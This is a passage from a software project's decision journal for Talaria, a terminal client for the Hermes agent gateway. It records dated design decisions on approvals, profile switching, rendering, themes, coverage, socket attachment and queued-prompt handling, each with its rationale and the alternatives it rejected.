**Decision.** `read_answer(kind, outcome)` returns an `AnswerVerdict` — one of `error`, `not_sent`, `discarded`, `used`, plus the operator-facing reason and whether the control may go back. `_record_prompt_outcome` (one prompt) and `deny_all_approvals_live` (the whole queue) both switch on it. Neither reads `outcome.status`, `delivery_of`, or `gateway_refusal` directly.

**Rejected alternatives.** *Leave the two paths independent and fix deny-all in place* — a second correct copy, which is the arrangement that produced the defect. *Put the verdict in the domain* — it combines a transport outcome with a gateway reply body, and `gateway_refusal` and `delivery_of` already live at the UI boundary; moving all three would pull `RpcOutcome` into the domain core for no gain. *Keep the resolved count in every deny-all line* — an unacknowledged call carries no count, and the clause pushes the delivery note past `SYSTEM_LINE_CLIP`, which is where the reason lives.

**Correction, 2026-08-04.** Half of that last alternative's reasoning has since evaporated, and the decision should not be read as still resting on it. `SYSTEM_LINE_CLIP` no longer exists: it was split into `DETAIL_LINE_CLIP` (120) and `TRANSCRIPT_LINE_CLIP` (2000) once a live gateway showed the 120-character bound was Hermes's clip on a *one-row activity region*, wrongly generalized to Talaria's scrolling transcript. The deny-all line is nowhere near the new bound, so nothing is pushed past anything. **The alternative stays rejected on the other ground**, which was always the stronger one and does not depend on a length: an unacknowledged call carries no count, so the clause would tell the operator nothing.

**Rationale.** Three independent signals decide what a respond may be written down as: the JSON-RPC envelope, U7's delivery table, and the reply body (both ways this gateway discards an answer come back as successes). Deny-all read none of them, and it is the *only* action the interface offers once two approvals queue — so the design funnelled the safety-critical case into the one path that had never been hardened. This journal already carries the rule from a redaction defect of the same shape: a sanitizer attached to one selection rule is not a boundary.

`UNCOUNTED_RESOLUTION` exists for the third symptom: formatting a missing `resolved` count put Python's `None` in front of the operator, and "None resolved" reads in English as "none resolved" — the opposite of "the gateway did not say".

**Cost, stated plainly.** A dataclass and a function in `talaria/ui/app.py` that a reader must follow to see what a branch does, instead of four visible branches per path. Bought back by twenty-two mutations, five of which classify an outcome differently and turn both paths red at once.

**Revisit when.** A third answer path appears (a bulk answer for another bridge), or the gateway starts distinguishing "discarded" in the envelope rather than the body, which would collapse `gateway_refusal` into `delivery_of`.

### A profile's gateway address comes from Talaria's own config, because Hermes does not publish one

**Author.** v0.1 model-picker plan, unit U4 (the profile picker)

**Decision.** `GET /api/profiles` is treated as a *name and liveness* directory only. The endpoint each profile is dialled at comes from a new `[profiles.endpoints]` table in Talaria's `config.toml`, read by `config.profile_endpoints`. A profile is dialable only when the gateway's own `gateway_running` is true **and** Talaria has a configured address for it, and the picker marks those two failures with two different messages because they have two different fixes: start the gateway, or add a line to the config file.

**Evidence.** Measured against the running gateway on 2026-08-06, not read alone. `GET /api/profiles` answered with 37 rows carrying exactly fourteen keys — `description`, `description_auto`, `distribution_name`, `distribution_source`, `distribution_version`, `gateway_running`, `has_alias`, `has_env`, `is_default`, `model`, `name`, `path`, `provider`, `skill_count`. None of them is a URL, a host, or a port. Hermes's own row builder (`_profile_to_dict`, `hermes_cli/web_server.py`) sets exactly that set. The one location-shaped key, `path`, is a filesystem directory; a profile's `gateway_state.json` under it records a pid and no port either.

**Rejected alternatives.** *Derive a port from the profile directory* — makes Talaria depend on Hermes's on-disk layout, which ADR-0001 (Talaria is a client of a gateway it did not launch) and this repository's standing preference for transport interfaces over Hermes internals both refuse; and the port is not recorded there anyway, so the derivation would have to be a guess. *Probe a range of loopback ports and match profiles by asking each* — turns opening a picker into a port scan and would still need a rule for two gateways answering. *Refuse to ship the profile picker until Hermes publishes an endpoint* — the useful half (see which profiles exist and which are live) works today, and the configuration file is a route the operator already has.

**Cost, stated plainly.** An operator with several profiles must write their addresses down once. That is real setup friction and there is no way to remove it that does not invent an address.

**Revisit when.** Hermes publishes a per-profile endpoint on `GET /api/profiles`, or anywhere else; at that point the configured map becomes an override rather than the only source.

### The profile picker reconnects and never writes; `POST /api/profiles/active` has no code path

**Author.** v0.1 model-picker plan, unit U4 (KTD5)

**Decision.** Switching profile means dialling a different gateway. Talaria never calls `POST /api/profiles/active`. There is no constant for that path in `talaria/transport/admin.py`, no method that could reach it, and two tests assert the absence structurally rather than trusting review — `tests/transport/test_admin.py` scans the admin module with docstrings and comments stripped by `ast`, and `tests/transport/test_profile_switch.py` does the same to `talaria/transport/source.py`, which is where an implementer would most plausibly reach for "and tell the gateway".

**Evidence.** Hermes's own handler says it: `set_active_profile_endpoint` in `hermes_cli/web_routers/profiles.py` documents that the write "does not retarget the already-running dashboard process — it changes which profile subsequent CLI commands and gateways use."

**Rejected alternatives.** *Call the POST as well as reconnecting, to keep the machine consistent* — it changes a sticky preference for every later CLI invocation on that machine as a side effect of one operator switching view in one client, which is a larger blast radius than the act they asked for.

**Cost.** A test that scans source text is a test that can be defeated by an indirection. It is a backstop for a decision, not a proof, and is written as one.

**Revisit when.** Hermes grows an endpoint that retargets a running dashboard, which would make the write and the switch the same act.

### A failed profile switch names its state instead of restoring the old connection

**Author.** v0.1 model-picker plan, unit U4

**Decision.** `LiveSource.switch_to_endpoint` returns a `SwitchReport` — a reason, the transport state left behind, and a detail. Refusals decidable without a socket (closed source, no per-endpoint credential resolver, an endpoint that will not parse) happen *before* the existing connection is touched, so they cost the operator nothing; `SwitchReport.left_disconnected` is what separates those from the three that drop the old connection first (`credential_unavailable`, `auth_failed`, `connect_failed`). A switch that fails after dropping does **not** re-dial the previous endpoint.

**Rejected alternatives.** *Roll back to the previous gateway on failure* — the rollback is a second dial that can fail on its own, turning one legible failure into two, and it silently undoes what the operator asked for. *Report the failure as `auth_failed` whenever no connection results* — collapses "this machine could not produce a credential" into "that gateway refused one", which sends the operator to rotate a token that was never presented to anything; the transport already draws that distinction for the initial dial (`credential_unavailable`) and the switch reuses it rather than inventing a parallel vocabulary.

**Cost.** The operator can be left disconnected with nothing dialled. That is a real state and the decision is to *name* it, not to prevent it: the alternative hides the same state behind a second failure.

**Revisit when.** The transport grows a way to hold two connections at once, which would let the new one be proved before the old one is dropped.

## 2026-08-09

### Block markdown renders through Textual's widget family behind an ADR-first bounded-rendering claim

**Author.** v0.2 block-markdown planning session (the block-markdown-plan leaf of outcome talaria-v0-2).

**Decision.** The block-markdown plan (`docs/plans/2026-08-09-talaria-v0-2-block-markdown-plan.md`) locks eight choices; the load-bearing four: (1) the pane's bounded-rendering claim is restated as three measurable ceilings — mounted top-level renderables ≤ 600 read from Textual's own tree, per-boundary reconcile work proportional to the tail plus newly committed entries, and p99 append/apply latency under one 50 ms boundary on the adversarial workloads — recorded in ADR-0006 **before** implementation (R13's target-precedes-implementation rule). (2) The pane goes hybrid: one `Markdown` document per committed assistant/reasoning entry (entry = parser document is R15's isolation boundary), line widgets for every other kind, one live tail widget streamed via public `Markdown.append` at the 50 ms boundary with `update` for replace-wins interim paths — the unexported `MarkdownStream` is not depended on. (3) The parser configuration is part of the forgery boundary: `MarkdownIt("gfm-like")` with `html=False` and `linkify=False`, `open_links=False`, defang before parse — all three widget defaults are unsafe and each forbidden channel gets a proving test. (4) The styled-line-run fallback is invoked only by a red restated gate with measured evidence attached, and taking it amends R4 explicitly.

**Rejected alternatives.** *Commit-time-only block rendering* — rejected by operator choice in the brainstorm; streaming is fully progressive with accepted fence flicker. *Pinning the internal `MarkdownStream`* — buys backpressure Talaria's 50 ms coalescing already provides, at the price of a private-API dependency. *Restating the flattened line buffer* — would break `terminal_read` (v0.1 KTD10) and the projection pin `test_every_transcript_entry_survives_into_the_line_buffer`; instead the projection grows a second, entry-scoped surface and the line buffer moves zero bytes.

**Revisit when.** U6's gate re-run measures the widget family's cost against the ceilings — a red run with numbers attached is the only trigger for the fallback; or Textual is upgraded past 8.2.8, which trips the U3 pin test.

## 2026-08-30

### Talaria v0.5.0 has one shared-surface contract and one evidence-bound candidate

**Author.** Talaria v0.5.0 integrated run planning for issues #103–#111; full rationale, file map,
tests, and acceptance mapping are in
[`docs/plans/2026-08-30-talaria-v0-5-0-run-plan.md`](../plans/2026-08-30-talaria-v0-5-0-run-plan.md).

**Decisions.** The plan records eleven Key Technical Decisions (KTDs), mirrored here so later work
does not have to infer them from concurrent child branches:

1. **KTD1:** inspector, diff, and status projections are framework-free and consume only state the
   app already holds; no new transport, polling, repository scan, or per-render subprocess exists.
2. **KTD2:** theme browsing previews immediately, Escape restores the pre-open theme, and Enter
   leads to an explicit session/user/repository scope choice; browsing never writes.
3. **KTD3:** built-in themes are Python constants under `talaria/themes/`; imported themes are
   strict, canonical user-scope JSON documents with deterministic names and replacement.
4. **KTD4:** config normalization returns resolved values plus immutable visible startup notes.
   Invalid optional settings fall back; syntactically invalid TOML remains a clear launch error.
5. **KTD5:** `task_progress` replaces the needs-you summary row but computes its own
   completed-of-total form from held status facts and appends the queue-attention count; it does not
   reuse `talaria.domain.queue.summary_line`. HelpBar remains the documented adjacent key-hint row,
   StatusRegion retains shell output, and one StatusBar is last.
6. **KTD6:** slash-palette commands are primary, modal keys stay local, and F11 is only a secondary
   inspector alias whose real desktop delivery is measured during acceptance.
7. **KTD7:** inspector and diff share immutable changed-file and diff-selection view models; neither
   widget owns or mutates session state.
8. **KTD8:** a diff is indexed once, while every render is bounded to the viewport plus fixed
   overscan; intraline comparison is limited to visible pairs and capped long lines.
9. **KTD9:** requested inspector collapse and preferred diff mode remain separate from narrow-screen
   effective state, so widening restores session intent without persistence.
10. **KTD10:** every acceptance receipt names one run-branch commit and wheel digest. A repair makes
    a new candidate and invalidates evidence from the old one; installed environments are not patched.
11. **KTD11:** documentation and release consume the acceptance verdict exactly as observed and
    cannot improve it; version, tag, and release follow accepted integration through normal authority.

**Concurrency decision.** Four primary lanes develop new modules in exclusive linked worktrees. The
run owner serializes final edits to `talaria/ui/app.py`, `talaria/domain/commands.py`, and
`talaria/config.py` through a child-scoped lease against one canonical compose tree, command table,
and schema ledger. #109 uses its own worktree and begins its independent focus/scroll tests while its
theme-dependent half waits for #104.

**Candidate decision.** The unmerged run branch integrates #104, #105, #106, #107, #108, then #109;
only that checked and hashed tree produces the wheel tested by `talaria-t1` and `talaria-t2`. #110
records pseudo-terminal and live-session evidence, and #111 runs last.

**Revisit when.** An approved child issue changes, an accepted architecture decision is superseded,
or observed implementation evidence falsifies one of the fixed seams. A textual merge conflict or a
preference for another key name is not by itself a reason to reopen the decisions.

## 2026-08-31

### Talaria v0.5.0's visual surfaces are projections of one startup snapshot and already-held runtime state

**Author.** Talaria v0.5.0 implementation for issues #104–#109, recorded by issue #111 after all six
feature children were integrated.

**Decision.** The release candidate has one 58-token semantic theme vocabulary and four complete built-in
themes. `/theme` previews immediately, `Escape` restores, and `Enter` accepts only for the running
process; persistence is a separate `/theme save [user|repository]` action. The selection scopes are
built-in default, user file, repository file, and process session in increasing precedence. The
theme writer is deliberately narrow: it changes only `[theme].name`, verifies the semantic edit,
preserves all other bytes, and atomically replaces the file.

The true-bottom bar is exactly one row after the help bar. It receives the held projection once per
serialized render boundary, and captures the launch directory and Git branch once when the app is
built. Its seven segment names, order, caps, fallback notices, and breakpoints are configuration;
`/bar` is a process-only toggle. `StatusRegion` remains a separate body surface for bounded command
output and startup notices. `task_progress` computes completed-of-total from held status facts and
appends the queue-attention count rather than reusing `talaria.domain.queue.summary_line`; `/needs`
retains the full queue.

The inspector and diff viewer are views over immutable domain projections derived from the current
session's retained state. Neither opens a gateway method, scans the working tree, nor starts a poll.
The inspector separates requested open state from its automatic below-120-column collapse. The diff
viewer separates preferred mode from its forced below-112-column unified mode. Both restore intent
when the terminal widens and persist no geometry, selection, or mode across process restart. Empty
state is literal. Diff behavior is read-only in data source, labels, commands, keymap, and helpers.

Focus cues, transcript identity, connection state, and queue attention retain words or glyphs rather
than depending on color. Focus changes repaint existing cells without changing height. One immutable
`ui.reduced_motion` startup value controls static decorative frames and immediate routed scroll, and
one entry/source-offset anchor rule carries unpinned transcript reading across streaming, status,
theme, inspector, and resize changes.

**Implementation corrections to the planning record.** The global inspector binding is `Ctrl+B`,
not the F11 alias described in the 2026-08-30 Key Technical Decision summary. Theme `Enter` accepts
the current process selection directly; user and repository persistence are explicit commands, not
a scope chooser shown by `Enter`. These are the merged bindings documented for v0.5.0.

**Configuration decision.** Files are additive startup inputs. Missing new keys take defaults, and
old files remain valid. Optional invalid values produce visible bounded fallbacks; malformed TOML
remains a named launch error. There is no external-file watcher or live reload. The only live
configuration-like actions are the process-local theme and bar controls, with explicit theme save
still taking effect from the next startup file read.

**Superseded implementation note (2026-08-31).** This record previously said configuration
normalization accepted only built-in theme slugs. That reading was wrong: `load_config` includes the
canonical stored user-theme slugs when it validates `theme.name`. Once an imported theme document
exists under the user theme directory, saving its slug survives restart. The library is still read
only once per process, consistent with the release's restart-to-apply decision.

**Superseded decision (2026-09-04, issue #140 / C1).** The v0.5.0 explicit-save persistence requirement
("`/theme` previews immediately, `Escape` restores, and `Enter` accepts only for the running process;
persistence is a separate `/theme save [user|repository]` action") is superseded per the operator's
2026-09-04 preference (operator design selection D1). An explicit theme selection (`/theme select <name>`
or `Enter` in the `/theme` picker) persists `theme.name` to user configuration scope immediately.
Picker navigation previews session-only, and `Escape` restores the persisted theme. Explicit save via
`/theme save repository` remains for repository-scope persistence.

**Evidence boundary.** These decisions record merged code and its tests. They do not claim the
candidate wheel has passed issue #110's real-terminal acceptance run; installation and release notes
remain evidence-bound until that run produces receipts.

**Revisit when.** A new visual surface needs data the process does not hold, a setting genuinely
needs live external reload, or a writable diff action is separately approved. None is implied by
this release.

## 2026-10-23 — The Rust workspace has an 80% line-coverage floor

**Decision.** Measure hand-written source across the workspace with
`cargo llvm-cov --workspace --ignore-filename-regex /generated/ --fail-under-lines 80`.
The floor is 80% of lines, with no branch-coverage requirement. Generated protocol
source under `src/generated/` is excluded before the contract generator arrives.
The same command lives in continuous integration and the repository profile.

Inline `#[cfg(test)]` code counts. A compiler probe on Rust 1.98.1 rejects
`#[coverage(off)]` with error E0658 (experimental feature), so stable Rust cannot
exclude those inline modules with that attribute. Whether integration-test files
under `tests/` count must be read from the first successful coverage summary.
Local measurement was blocked: `failed to find llvm-tools-preview, please install
llvm-tools-preview, or set LLVM_COV and LLVM_PROFDATA environment variables`.
The build host has Homebrew Rust 1.98.1 without rustup; the continuous-integration
coverage job installs the pinned toolchain and components and is the measurement authority.

**Rationale.** A line floor guards new hand-written behaviour without letting generated
types dominate the result. The initial libraries contain only crate documentation,
so the placeholder command line provides the initial executable source.

**Revisit when.** The operator changes the proposed floor or coverage-check requirement,
or stable Rust supports a deliberate change to what test code counts. Only P0-03
may change the generated-source exclusion command, together with its profile entry
and matching repository test
([roadmap](../handoff/2026-10-22-next-steps/07-roadmap-and-work-units.md#p0-03--vendor-and-generate-the-hermes-contract)).

## 2026-10-23 — Keep gateway attachment narrow and preserve the authenticated socket

**Decision.** The Rust gateway client keeps discovery, ticket minting, socket upgrade and
the opening exchange in separate modules. It uses the existing pinned tokio-tungstenite
0.26.2 dependency over a directly opened loopback TCP socket, without name resolution,
proxy configuration, or an Origin header. Tickets are consumed by connection, excluded
from Display and serialization, and redacted by Debug. Library errors retain typed causes
or status codes rather than response bodies or library error text.

The client checks node types, ownership, permissions and the control peer's user identifier
before sending bytes. Group-write on a home is accepted because the peer authenticates the
listener; ticket refusal then explains Hermes' stricter home policy. Ensure is bounded,
opt-in for automated callers, and forbidden for incompatible gateways and named-profile
homes. The opening exchange retains raw method frames in arrival order and hands the same
socket to the next unit with request identifier 3.

**Rationale.** These boundaries implement issue #198 without taking responsibility for
gateway lifetime, session creation, reconnecting, or request dispatch. Keep Hermes behavior
at the transport boundary; change its presentation to typed, redacted errors; drop implicit
gateway replacement and launcher policy. The unknown-profile next step omits the spec's
parentheses so its final character is a full stop, as requirement 17 and the frozen test
require. Its meaning is unchanged.

**Evidence boundary.** The local pre-build was rebased onto the merged generated contract
from issue #196 (`ace72b5`). Temporary contract definitions were removed. The opening exchange
constructs the generated empty-map `RuntimeDescribeParams` newtype. Live acceptance passed
on the candidate commit against Hermes v0.22.4 (code revision `4d04303818b6`, matching
`crates/hermes-contract/PINNED`): the three ignored live tests each printed
`LIVE_ATTACH_RESULT: PASSED` under `TALARIA_LIVE_REQUIRE=1`, recorded in pull request #290.

**Pre-build verification.** Formatting and Clippy with warnings denied passed, and the
client suite passed all 30 non-live tests. An independent isolated run confirmed that count.
Before the operator's fixture profile was served, the live tests skipped; with it served they
passed (above), and a skip was never counted as acceptance. All 33 original test declarations
remain; no new ignores were added. For the old gateway's duplicate derived profile names, the test helper verifies a
revision mismatch through a separate private, same-user socket probe before allowing the
skip. This does not relax production discovery or turn unsafe nodes into skips.

**Revisit when.** The generated contract changes an imported type or method marker, or
Hermes publishes a different native attachment contract. Re-run the complete client checks
and required live fixture acceptance after integration.

## 2026-10-24 — Keep replay request shaping local and closure time in the channel

**Decision.** The liveness module sends `session.resume` and `session.events.since`
through the existing raw-call interface with explicit parameter objects, then decodes
the replies into generated contract types. It retains the original replay result for
event extension fields and nulls. Neither the general RPC implementation nor connection
setup needs a replay-specific modification; both are restored to the main branch.

**Narrow channel exception.** Keep `ChannelStats.closed_at`, its reset at generation
start, its assignment on the first recognized closure, and its focused lifecycle test.
The timestamp records when the channel actor recognizes closure, rather than when the
liveness task eventually consumes its notification. Pending calls can wake before that
notification is consumed, so replay completion consults the same channel-owned closure
state before interpreting a failed call. Backoff uses the recorded time to avoid counting
time spent behind queued events or a blocked consumer as a stable connection.

**Rejected alternative.** Recording the time in liveness, or checking its inbound queue
before replay completion, cannot recover the original closure time. A closure may be
behind ordinary inbound items, and draining them would require buffering or reordering.
The channel-owned timestamp preserves those boundaries with one optional field. Duplicate
and stale closures leave it unchanged; a new generation clears it. The replay guard is a
check of observed channel state, not an atomic exclusion of every later socket failure.


## 2026-10-23 — Markdown returns styled lines and prepares highlighting separately

**Decision.** Keep the Markdown engine independent of terminal output. It returns owned
ratatui lines and sanitizes incoming text before parsing. Keep Markdown constructs,
change their presentation to terminal-width blocks, and discard server-rendered terminal
text. The pinned Hermes v0.22.4 contract (`4d04303818b6`) permits both text and rendered
fields on message deltas; only caller-provided text enters this engine.

Syntax grammars load on an explicitly requested background thread. Readiness is published
after warming Rust, Python and shell. Until then code stays plain. Cache complete code
lines and parser state; render an incomplete line from cloned state. Colours map to named
terminal colours rather than a detected palette. The history adapter renders assistant
and reasoning cells as Markdown, with a dim base for reasoning, and delegates other cells
to the existing plain renderer. The live adapter clips already-wrapped tail lines.

**Rationale.** Committed blocks cannot be redrawn. Complete-line commit boundaries and
one separator at the start of each later block preserve streaming equivalence. Keeping
loading outside rendering avoids a first-frame stall and leaves startup policy with the
caller. Width changes affect only pending output. The two adapters retain ownership of
session state in the domain core and terminal output in the terminal module.

## 2026-10-24 — Splice archived_truncated into the generated transcript row

**Decision.** Hermes marks the first transcript row with `archived_truncated: true` when its byte
budget left older archived history out (`gateway/session_local_recovery.py:313-314` at the pinned
commit), but the published contract does not declare the field. `contract_gen.py` now adds it to
the typify output for `TranscriptMessage` and its builder through `postprocess_schemas_rs`, and the
field decodes through `overrides::deserialize_archived_truncated`: a boolean is kept, and any other
value reads as absent rather than failing the row. `overrides.rs` also carries a standalone
`TranscriptMessageOverride` for callers that decode only the extra fields. This extends the
2026-10-23 generator decision, which kept protocol corrections in `overrides.rs`; a field the
schema omits cannot be added there without a parallel type, so the generator places it and
`overrides.rs` owns how it decodes.

**Guards.** The splice needs exactly one match at each of its six sites. A changed typify shape
stops generation instead of emitting partial code, and a contract that starts declaring the field
stops generation with an instruction to remove the splice. Output with no `TranscriptMessage` at
all, such as the offline test fakes, passes through unchanged.

**Rejected alternatives.** Editing the vendored contract would break its byte-for-byte match with
Hermes. A wrapper type with `#[serde(flatten)]` around the generated row would change every
`Vec<TranscriptMessage>` in the generated replies. A custom typify template was rejected by the
2026-10-23 decision.

**Revisit when.** Hermes declares `archived_truncated` in its published contract; delete the splice
and the custom deserializer, then regenerate.

## 2026-10-24 — Headless print owns one finite admission

**Amendment, 2026-12-19.** With `--json-schema`, headless print owns at most
two finite admissions. The second is solely to correct a completed answer
that fails validation. It uses a fresh submission identifier on the same
session before detach. `--no-correction`, a stop or an expired deadline rules
out that admission. The default remains one finite admission.

One correction lets scripts use the workflow validator without reopening a
session or resending a prompt whose outcome is unknown. An unbounded retry
loop would make the cost unpredictable. Revisit the limit if Hermes offers
native schema enforcement for finite prompts.

**Decision.** `talaria -p` creates sessions with source `oneshot`, keeping scripted
runs out of interactive pickers while allowing explicit resume by session id.
It uses the shared session opening and recovery service, then refreshes the raw
snapshot to inspect pending admissions without changing that service's API.

Completion outcome takes precedence over contradictory legacy status fields;
status is the fallback when outcome is absent. A voice-stop response exits 4
because no headless answer was started, although Hermes's interactive client
treats that response as success. A local signal or deadline cancels our queued
admission or interrupts only our known execution generation, then detaches;
detachment alone does not stop gateway execution. Other failures preserve their
documented exit codes, and JSON always emits one versioned result object.

**Rationale.** Scripts need stable exit semantics and must never stop another
viewer's work. Raw completion and pending fields compensate for narrow generated
projections at the adapter boundary. Issue #230 owns saved-default integration
in the shared launch and session modules; this implementation leaves those
modules unchanged.

## 2026-10-24 — New-session model defaults belong to Talaria

**Decision.** Model and effort picks change the attached session. Choosing the
wider scope saves an explicit Talaria default for that profile in `models.json`;
it never writes the Hermes profile's model. Model and provider are saved as a pair,
while effort can change independently. Command-line flags win by field group;
resume and continue retain their session settings. Unknown top-level saved-file
keys are dropped on write, and malformed files are never overwritten.

The pure model reducer and shared mutation ledger decide retries, confirmations,
deferred state and exact notices. Application services perform typed native calls
and file persistence; the terminal adapter owns only immutable display projections
and focus. Every asynchronous result returns through the application channel.

**Rejected alternatives.** Global model configuration writes would change other
clients and lack a native socket API at the pinned revision. A client-side held
effort would compete with Hermes's ordered drain. Raw mutation calls would conceal
a generated-contract defect, so the narrow generator projections are corrected
instead. Filesystem methods on the domain type would violate the pure-core boundary;
the storage extension trait belongs to the application layer.

**Revisit when.** Hermes gains a supported profile-default socket operation or
declares these result and optional-parameter serialization rules explicitly.
## 2026-10-24 — Route `!` and `/btw` before slash lines, send them at once, and never retry them

**Decision.** The submit path in `crates/talaria-app/src/app.rs` checks, in order: a draft whose
first character is `!` (on the raw draft), a `/btw` line, slash lines, the held-prompt rule, then
`prompt.submit`. A blank `!` or `/btw` shows its hint with or without a session; a non-blank one
with no open session shows the no-session notice and keeps the draft. Both calls start at once in
their own task (`AppEffect::Side`), never behind a prompt or a turn, and neither is retried: a lost
shell reply is shown as "may or may not have run", and a lost side reply waits for an answer that
matches by question. `/btw` calls `prompt.btw` and never `slash.exec`, where Hermes Desktop found
the answer is lost. `/btw` is an entry of the local command table (`LocalAction::Btw`), so the
submit path reaches it through the same slash dispatch as `/quit` and calls `btw_command`. A blank
`!` and a bare `/btw` clear the composer, show their hint, and are taken back out of Up-arrow
recall, because the composer records every Enter before the app knows what the line was.

**Rationale.** Hermes keeps both calls out of its admission queue, and its own terminal UI runs a
typed `!` at once while busy; a side question is most useful while the agent works. A command may
have side effects and a side question costs tokens, and Hermes has a cancel for neither, so an
unknown outcome is reported, not repeated. The pending work is a row in a live section, never a
cell, so a missing answer can never hold back scrollback; a 300-second timeout, decided by the
reducer on the app's clock ticks, reports it instead.

**Rejected alternatives.** Checking `!` ahead of the queued-prompt edit mode, as Hermes's terminal
UI does: once that mode exists it goes first, so an edited queued prompt that starts with `!`
stays a prompt. Queuing `!` behind turns would delay a quick `!git status` for a whole turn. A pending cell was rejected because the ledger commits only a final
prefix. A second connection for `!`, which would stop a running command delaying interrupts, is
out of scope and left as an operator question.

**Revisit when.** Hermes adds a cancel for either call, makes `shell.exec` run beside its request
lane, or the slash-command palette merges and takes over `/btw` routing.

## 2026-10-24 — Skin from runtime.describe, not gateway.ready

**Decision.** Talaria takes the Hermes skin from the `skin` of the `runtime.describe` result at
launch and after every reconnect, and from live `skin.changed` events. A `gateway.ready` skin is
used only when a handshake has no describe skin, and the app does not keep `gateway.ready` today.
A replayed `skin.changed` is ignored, because the describe after the reconnect is newer.

**Rationale.** `gateway.ready` is resolved before the connection's profile scope is applied, so
for a served profile other than the gateway's launch home it can carry the wrong profile's skin;
`runtime.describe` is resolved for the profile that owns the connection. `{}` means no skin and
Talaria's own colours, which is the same intent as Hermes's "default theme".

**Rejected alternatives.** The roadmap's `gateway.ready` source (wrong profile). Waiting for
`skin.changed` after a reconnect (the watcher sends only on change, so a missed change would
stay). Retrying the reconnect describe until it succeeds (load during an outage); one retry after
a second, plus `/skin` as a manual refresh, is the bounded middle.

**Revisit when.** Hermes resolves `gateway.ready` per profile, or adds a skin to the session
snapshot.

## 2026-10-24 — Talaria never repaints the terminal background

**Decision.** Skins colour foregrounds only: no `*_bg` fill, no `background` key, and no OSC 10 or
11 repaint of the terminal's default colours. Body text keeps the terminal's own foreground, and
skin colours below Hermes's contrast floor for the real or assumed background are lifted the way
Hermes's terminal interface lifts them.

**Rationale.** Finished output lives in the terminal's native scrollback. Repainting the
background changes everything above, including other programs' output, and has to be undone on
every exit path, crashes included. Without a painted background every skin stays readable.

**Rejected alternatives.** Hermes's own repaint when a skin authors `background` (scrollback and
crash cost). Mapping `banner_text` onto body text (unreadable on the wrong background).

**Revisit when.** Talaria owns a full-screen surface whose background it already paints.

## 2026-10-24 — Sixteen colours means no skin

**Decision.** On a 16-colour terminal, with `[theme] follow_hermes_skin = false`, or with colour off
(`NO_COLOR`, `TERM=dumb`, `[theme] colors = "none"`), the skin is not applied and `/theme` says
why. Colour off also removes the phase 1 named colours from the themed surfaces and keeps bold,
italic and underline.

**Rationale.** A skin's hex colours cannot be represented faithfully in the user's 16 palette
entries, which the user may have configured differently; the named defaults already follow that
palette. 256 colours map each skin colour to the nearest xterm index, and 24-bit uses it exactly.

**Rejected alternatives.** Mapping hex colours onto the 16 named colours (guesses at a palette
Talaria cannot see).

**Revisit when.** Terminals report their 16-colour palette at start-up as reliably as they answer
OSC 10 and 11.

## 2026-10-24 — Shift+Tab switches the session bypass only

**Decision.** For #237, Shift+Tab (`approvals_toggle`) sends `config.set {session_id, key: "yolo",
value: "1" | "0"}` for the session in front, with the value always explicit. It never changes the
profile's `approvals.mode`. This departs from the roadmap row, which cycled the mode; the planning
ruling on #214 approved the departure.

**Rationale.** The profile's mode is shared by every session of the profile, background sessions
included, so a key that cycles it changes what runs elsewhere. Hermes's own terminal interface binds
Shift+Tab to the same per-session toggle (`ui-tui/src/app/useInputHandlers.ts`). An explicit value
makes a retry idempotent, where an absent value toggles and a retry undoes itself.

**Rejected alternatives.** Cycling `approvals.mode` with `config.set`: it reaches background
sessions. Sending `yolo` with `scope: "global"`: Hermes routes that to a different handler that
flips the whole profile between `off` and `manual`, losing `smart` (see `LEARNINGS.md`, same date).

**Revisit when.** Hermes offers a per-session approval mode, or the operator answers the open
question on this decision differently.

## 2026-10-24 — The approvals segment shows only values Hermes confirmed

**Decision.** For #237, Talaria stores neither approval setting. The segment shows `manual` or
`smart` only when Hermes's last answers confirmed both the profile's mode and that the session's
bypass is off. A failed read, or a write or Hermes command whose outcome could not be confirmed,
shows `approvals: unknown` until the next successful read. The bypass is read only with
`config.get yolo`, never from a snapshot or a `session.info` event.

**Rationale.** A wrong `manual` hides that dangerous commands run without asking. The snapshot's
`yolo` is the in-memory flag, which is false after a gateway restart while the stored bypass is
still on (see `LEARNINGS.md`, same date).

**Rejected alternatives.** Keeping the last known value through a failed read: it can show a
setting that no longer holds. Polling: Hermes sends no change event, and reads at session open,
turn end and reconnect cover the changes Talaria can cause or observe.

**Revisit when.** Hermes publishes an event when either setting changes.

**Changed on 2026-12-28.** It does for the profile's mode, and
[the event is a reason to read it](#an-event-about-the-approval-mode-is-a-reason-to-read-it-and-no-answer). For the bypass this
entry stands.

## 2026-10-24 — `/permissions`, not `/approvals`, and `/cd` refused while a turn runs

**Decision.** For #237, Talaria's local command for the approval settings is `/permissions`
(`manual`, `smart`, `off` twice within 30 seconds, `session off`, `session default`), and Hermes's
own `/approvals` stays a pass-through to Hermes. `/cd` is refused while a turn runs.

**Rationale.** Reusing `/approvals` would shadow a Hermes command with different arguments.
Hermes Desktop disables its folder change while a turn runs, and a move mid-turn would change the
folder under a running tool. `off` changes every session of the profile, so it needs a second
command.

**Rejected alternatives.** Intercepting `/approvals`; queueing `/cd` until the turn ends, which
hides when the move happens.

**Revisit when.** The operator answers the open questions on these two choices differently, or
Hermes lets a move wait for the turn.

## 2026-10-25 — One app-held folder feeds the status line and `/cd`

**Decision.** For #237, the application keeps one `SessionFolder` for the foreground session
(`crates/talaria-app/src/app.rs`, field `folder`). It is seeded from the opened session's snapshot,
takes `session.info`'s `cwd` for that session only, and takes a confirmed move's folder and branch.
The view hands it to the status line, which no longer reads the snapshot's `cwd` and `branch`, and
the `/cd` reducer resolves relative paths against it.

**Rationale.** A move changes the folder without a new snapshot, and `session.info` carries the new
`cwd` but no branch. Reading the snapshot would show the old folder after a move. A second copy
would let the status line and `/cd` disagree about where the session works.

**Rejected alternatives.** Patching the opened session's summary in place, which gives the session
summary two writers; asking Hermes for a fresh snapshot after every move, which costs a round trip
and still lacks the branch until it answers.

**Revisit when.** Hermes's `session.info` reports the branch, or the session summary gains a folder
owner of its own.
## 2026-10-25 — Reorder queued prompts by re-admission

**Decision.** For #232, Talaria moves a queued prompt, restores an edited prompt's place, and puts
a prompt at the head for "send now" by re-admitting rows in the wanted order with
`prompt.replace_queued`. A planner keeps the longest prefix of the target order that is already a
subsequence of the gateway's order and re-admits the rest, one replace per step, each after the
previous result. Plans act on `queued` rows only, and a row without the `replace` control means
nothing is sent. The planning ruling on #214 approved this.

**Rationale.** Hermes v0.22.4 has no reorder verb ("one FIFO per session",
`gateway/session_queued_controls.py:1-4`). `prompt.replace_queued` retires a row and admits its
text at the FIFO tail in one write, and an exact retry replays the same admission, so each step is
safe to retry after a lost reply.

